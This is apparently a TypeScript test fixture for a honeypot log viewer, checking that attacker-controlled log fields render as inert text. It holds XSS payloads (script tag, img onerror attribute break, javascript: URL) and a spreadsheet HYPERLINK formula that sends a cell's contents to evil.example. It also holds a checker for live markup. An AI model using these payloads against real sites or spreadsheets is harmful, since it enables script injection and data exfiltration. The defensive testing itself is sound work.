import type { GideonEvent } from "@/lib/types"

// Attacker-controlled strings as they could appear in honeypot log fields.
export const SCRIPT = "<script>alert(1)</script>"
export const ATTR_BREAK = `"><img src=x onerror=alert(1)>`
export const JS_URL = "javascript:alert(1)"
export const CSV_FORMULA = `=HYPERLINK("http://evil.example/?d="&A1,"click me")`
export const PAYLOADS = [SCRIPT, ATTR_BREAK, JS_URL, CSV_FORMULA]
/**
 * Raw protocol bytes as they reach the log: control characters, bytes that weren't
 * valid UTF-8 (U+FFFD), a bidi override, and markup mixed in.
 */
export const BINARY = `\u0016\u0003\u0001\u0000\ufffd\ufffd${SCRIPT}\r\n\u202e\u0007\u007f`
/** How BINARY is displayed: dim escapes, the markup as plain text. */
export const BINARY_SHOWN = `\\x16\\x03\\x01\\0··${SCRIPT}\\r\\n\\u{202e}\\x07\\x7f`

export function evilEvent(over: Partial<GideonEvent> = {}): GideonEvent {
  return {
    DateTime: "2026-12-19T10:00:00Z",
    RemoteAddr: `${ATTR_BREAK}:22`,
    Protocol: "SSH",
    Command: SCRIPT,
    CommandOutput: `${SCRIPT} ${ATTR_BREAK}`, // e.g. an LLM reply echoing the payload
    Status: "Interaction",
    Msg: ATTR_BREAK,
    ID: "sess-1",
    Environ: "",
    User: ATTR_BREAK,
    Password: CSV_FORMULA,
    Client: SCRIPT,
    Headers: `Referer: ${JS_URL}`,
    HeadersMap: { Referer: [JS_URL], "X-Evil": [SCRIPT] },
    Cookies: ATTR_BREAK,
    UserAgent: SCRIPT,
    HostHTTPRequest: JS_URL,
    Body: CSV_FORMULA,
    HTTPMethod: "GET",
    RequestURI: JS_URL,
    Description: SCRIPT,
    SourceIp: ATTR_BREAK,
    SourcePort: "4444",
    TLSServerName: JS_URL,
    Handler: SCRIPT,
    Metadata: { link: JS_URL, note: ATTR_BREAK },
    ...over,
  }
}

/**
 * Fails if the DOM under `root` holds anything an injected payload could have produced:
 * script-capable elements, inline event handlers, or javascript:/data: URLs.
 */
export function assertNoLiveMarkup(root: ParentNode) {
  const banned = root.querySelectorAll("script, img, iframe, frame, object, embed, base, form, meta, link")
  if (banned.length) throw new Error(`unexpected element(s): ${[...banned].map((e) => e.outerHTML).join(", ")}`)
  for (const el of root.querySelectorAll("*")) {
    for (const a of el.attributes) {
      if (/^on/i.test(a.name)) throw new Error(`event-handler attribute ${a.name} on <${el.tagName}>`)
      if (/^(href|src|action|formaction|xlink:href|srcdoc|data)$/i.test(a.name)) {
        if (/^\s*(javascript|data|vbscript):/i.test(a.value)) throw new Error(`${a.name}="${a.value}" on <${el.tagName}>`)
      }
    }
  }
}
